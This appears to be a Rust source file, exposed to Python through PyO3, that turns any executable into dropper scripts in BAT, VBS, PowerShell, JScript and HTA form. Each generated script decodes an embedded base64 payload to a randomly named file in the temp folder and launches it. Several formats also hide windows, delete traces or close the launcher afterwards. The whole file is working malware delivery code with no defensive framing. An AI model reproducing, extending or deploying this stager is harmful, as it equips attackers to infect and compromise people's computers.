

use pyo3::prelude::*;
use base64::{Engine as _, engine::general_purpose};

/// Max chars per echo line for BAT (cmd.exe line limit is 8191)
const BAT_CHUNK: usize = 2000;

pub fn wrap(data: Vec<u8>, format: &str) -> PyResult<String> {
    let b64 = general_purpose::STANDARD.encode(&data);

    match format {
        // ---------- BAT: chunked base64 + certutil decode + silent launch ----------
        "bat" => {
            let mut s = String::from(
                "@echo off\r\n\
                 set \"R=%RANDOM%\"\r\n\
                 set \"E=%TEMP%\\~gv%R%.exe\"\r\n\
                 set \"B=%TEMP%\\~gb%R%.b64\"\r\n\
                 type nul>\"%B%\"\r\n",
            );
            // Write the base64 in chunks so we never hit cmd's line limit
            for chunk in b64.as_bytes().chunks(BAT_CHUNK) {
                s.push_str(&format!("echo {}>>\"%B%\"\r\n", String::from_utf8_lossy(chunk)));
            }
            s.push_str(
                "certutil -f -decode \"%B%\" \"%E%\" >nul\r\n\
                 del /f /q \"%B%\" >nul 2>&1\r\n\
                 start \"\" \"%E%\"\r\n",
            );
            Ok(s)
        }

        // ---------- VBS: MSXML base64 decode -> ADODB stream -> run ----------
        "vbs" => Ok(format!(
            "Dim b: b=\"{b64}\"\r\n\
             Dim x: Set x=CreateObject(\"MSXML2.DOMDocument.3.0\")\r\n\
             Dim n: Set n=x.createElement(\"b64\")\r\n\
             n.dataType=\"bin.base64\"\r\n\
             n.text=b\r\n\
             Randomize\r\n\
             Dim w: Set w=CreateObject(\"WScript.Shell\")\r\n\
             Dim p: p=w.ExpandEnvironmentStrings(\"%TEMP%\\\\\")&\"~gv\"&Int(Rnd()*100000000)&\".exe\"\r\n\
             Dim st: Set st=CreateObject(\"ADODB.Stream\")\r\n\
             st.Type=1\r\n\
             st.Open\r\n\
             st.Write n.nodeTypedValue\r\n\
             st.SaveToFile p,2\r\n\
             st.Close\r\n\
             w.Run chr(34)&p&chr(34),1,False\r\n",
            b64 = b64
        )),

        // ---------- PS1: base64 -> write temp exe -> run + wait-then-delete helper ----------
        "ps1" => Ok(format!(
            "$b='{b64}'\r\n\
             $p=\"$env:TEMP\\~gv$([guid]::NewGuid().ToString('N').Substring(0,8)).exe\"\r\n\
             [IO.File]::WriteAllBytes($p,[Convert]::FromBase64String($b))\r\n\
             $id=(Start-Process $p -PassThru).Id\r\n\
             Start-Process powershell -WindowStyle Hidden -ArgumentList '-NoProfile','-Command',\"Wait-Process -Id $id; Remove-Item '$p' -Force\"\r\n",
            b64 = b64
        )),

        // ---------- JS: MSXML decode -> ADODB stream -> run WITHOUT wait ----------
        "js" => Ok(format!(
            "var b='{b64}';\r\n\
             var x=new ActiveXObject('MSXML2.DOMDocument.3.0');\r\n\
             var n=x.createElement('b64');\r\n\
             n.dataType='bin.base64';\r\n\
             n.text=b;\r\n\
             var w=new ActiveXObject('WScript.Shell');\r\n\
             var p=w.ExpandEnvironmentStrings('%TEMP%\\\\')+'~gv'+((Math.random()*100000000)|0)+'.exe';\r\n\
             var s=new ActiveXObject('ADODB.Stream');\r\n\
             s.Type=1;s.Open();s.Write(n.nodeTypedValue);s.SaveToFile(p,2);s.Close();\r\n\
             w.Run('\"'+p+'\"',1,false);\r\n",
            b64 = b64
        )),

        // ---------- HTA: same as JS, wrapped in HTML, closes window after ----------
        "hta" => Ok(format!(
            "<html><body><script>\r\n\
             var b='{b64}';\r\n\
             var x=new ActiveXObject('MSXML2.DOMDocument.3.0');\r\n\
             var n=x.createElement('b64');\r\n\
             n.dataType='bin.base64';\r\n\
             n.text=b;\r\n\
             var w=new ActiveXObject('WScript.Shell');\r\n\
             var p=w.ExpandEnvironmentStrings('%TEMP%\\\\')+'~gv'+((Math.random()*100000000)|0)+'.exe';\r\n\
             var s=new ActiveXObject('ADODB.Stream');\r\n\
             s.Type=1;s.Open();s.Write(n.nodeTypedValue);s.SaveToFile(p,2);s.Close();\r\n\
             w.Run('\"'+p+'\"',1,false);\r\n\
             window.close();\r\n\
             </script></body></html>",
            b64 = b64
        )),

        _ => Ok("Unknown".to_string()),
    }
}
